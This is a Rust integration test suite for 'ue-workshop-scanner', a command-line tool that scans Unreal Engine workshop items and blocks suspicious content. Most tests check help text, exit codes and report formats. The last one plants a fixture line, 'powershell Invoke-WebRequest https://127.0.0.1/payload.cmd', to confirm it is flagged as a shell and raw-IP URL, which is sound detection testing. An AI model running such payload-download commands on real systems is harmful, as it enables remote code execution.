use std::process::{Command, Output};

fn run(arguments: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_ue-workshop-scanner"))
        .args(arguments)
        .output()
        .expect("scanner process should start")
}

#[test]
fn help_describes_inputs_and_exit_codes() {
    let output = run(&["--help"]);
    let stdout = String::from_utf8_lossy(&output.stdout);

    assert!(output.status.success());
    assert!(stdout.contains("<file.utoc|directory>"));
    assert!(stdout.contains("0 allow"));
    assert!(stdout.contains("4 incomplete/error"));
}

#[test]
fn version_uses_the_package_version() {
    let output = run(&["--version"]);
    let stdout = String::from_utf8_lossy(&output.stdout);

    assert!(output.status.success());
    assert_eq!(
        stdout.trim(),
        format!("ue-workshop-scanner {}", env!("CARGO_PKG_VERSION"))
    );
}

#[test]
fn missing_input_fails_closed() {
    let output = run(&["definitely-missing-workshop-item"]);
    let stderr = String::from_utf8_lossy(&output.stderr);

    assert_eq!(output.status.code(), Some(4));
    assert!(stderr.contains("input does not exist"));
}

#[test]
fn lists_the_meccha_game_profile() {
    let output = run(&["--list-games"]);
    let stdout = String::from_utf8_lossy(&output.stdout);

    assert!(output.status.success());
    assert!(stdout.contains("meccha-chameleon"));
    assert!(stdout.contains("4704690"));
}

#[test]
fn unknown_game_profile_fails_closed_with_a_discoverable_error() {
    let output = run(&["fixture", "--game", "unknown-game"]);
    let stderr = String::from_utf8_lossy(&output.stderr);

    assert_eq!(output.status.code(), Some(4));
    assert!(stderr.contains("unknown game profile: unknown-game"));
    assert!(stderr.contains("use --list-games"));
}

#[test]
fn invalid_output_format_fails_closed_before_scanning() {
    let output = run(&["fixture", "--format", "yaml"]);
    let stderr = String::from_utf8_lossy(&output.stderr);

    assert_eq!(output.status.code(), Some(4));
    assert!(stderr.contains("unknown output format: yaml; expected json or summary"));
}

#[test]
fn writes_a_versioned_profile_aware_report_to_a_file() {
    let fixture = std::env::temp_dir().join(format!("uews-cli-fixture-{}", std::process::id()));
    let report = fixture.join("report.json");
    std::fs::create_dir_all(&fixture).unwrap();
    std::fs::write(fixture.join("readme.txt"), "benign fixture").unwrap();

    let output = Command::new(env!("CARGO_BIN_EXE_ue-workshop-scanner"))
        .arg(&fixture)
        .args(["--game", "meccha-chameleon", "--output"])
        .arg(&report)
        .output()
        .expect("scanner process should start");

    assert_eq!(output.status.code(), Some(4));
    assert!(output.stdout.is_empty());
    let value: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&report).unwrap()).unwrap();
    assert_eq!(value["schema_version"], 2);
    assert_eq!(value["game_profile"]["id"], "meccha-chameleon");
    assert_eq!(value["game_profile"]["steam_app_id"], 4_704_690);

    std::fs::remove_dir_all(fixture).unwrap();
}

#[test]
fn summary_mode_fails_closed_and_explains_incomplete_scans() {
    let fixture = std::env::temp_dir().join(format!("uews-summary-fixture-{}", std::process::id()));
    std::fs::create_dir_all(&fixture).unwrap();
    std::fs::write(fixture.join("readme.txt"), "benign fixture").unwrap();

    let output = Command::new(env!("CARGO_BIN_EXE_ue-workshop-scanner"))
        .arg(&fixture)
        .arg("--summary")
        .output()
        .expect("scanner process should start");
    let stdout = String::from_utf8_lossy(&output.stdout);

    assert_eq!(output.status.code(), Some(4));
    assert!(stdout.starts_with("block: yes\nverdict: incomplete\ncomplete: no\n"));
    assert!(stdout.contains("rules triggered: none"));
    assert!(stdout.contains("analysis issues:"));

    std::fs::remove_dir_all(fixture).unwrap();
}

#[test]
fn writes_summary_format_to_a_file_without_json() {
    let fixture =
        std::env::temp_dir().join(format!("uews-summary-file-fixture-{}", std::process::id()));
    let report = fixture.join("summary.txt");
    std::fs::create_dir_all(&fixture).unwrap();
    std::fs::write(fixture.join("readme.txt"), "benign fixture").unwrap();

    let output = Command::new(env!("CARGO_BIN_EXE_ue-workshop-scanner"))
        .arg(&fixture)
        .args(["--format", "summary", "--output"])
        .arg(&report)
        .output()
        .expect("scanner process should start");
    let text = std::fs::read_to_string(&report).unwrap();

    assert_eq!(output.status.code(), Some(4));
    assert!(output.stdout.is_empty());
    assert!(text.starts_with("block: yes\nverdict: incomplete\n"));
    assert!(!text.trim_start().starts_with('{'));

    std::fs::remove_dir_all(fixture).unwrap();
}

#[test]
fn summary_includes_exact_rule_evidence() {
    let fixture =
        std::env::temp_dir().join(format!("uews-summary-evidence-{}", std::process::id()));
    std::fs::create_dir_all(&fixture).unwrap();
    std::fs::write(
        fixture.join("payload.ps1"),
        "powershell Invoke-WebRequest https://127.0.0.1/payload.cmd",
    )
    .unwrap();

    let output = Command::new(env!("CARGO_BIN_EXE_ue-workshop-scanner"))
        .arg(&fixture)
        .arg("--summary")
        .output()
        .expect("scanner process should start");
    let stdout = String::from_utf8_lossy(&output.stdout);

    assert_eq!(output.status.code(), Some(3));
    assert!(stdout.contains("location: payload.ps1"));
    assert!(stdout.contains("evidence: [process-shell] \"powershell\" at byte 0 (ascii)"));
    assert!(stdout.contains("evidence: [raw-ip-url] \"https://127.0.0.1\""));

    std::fs::remove_dir_all(fixture).unwrap();
}
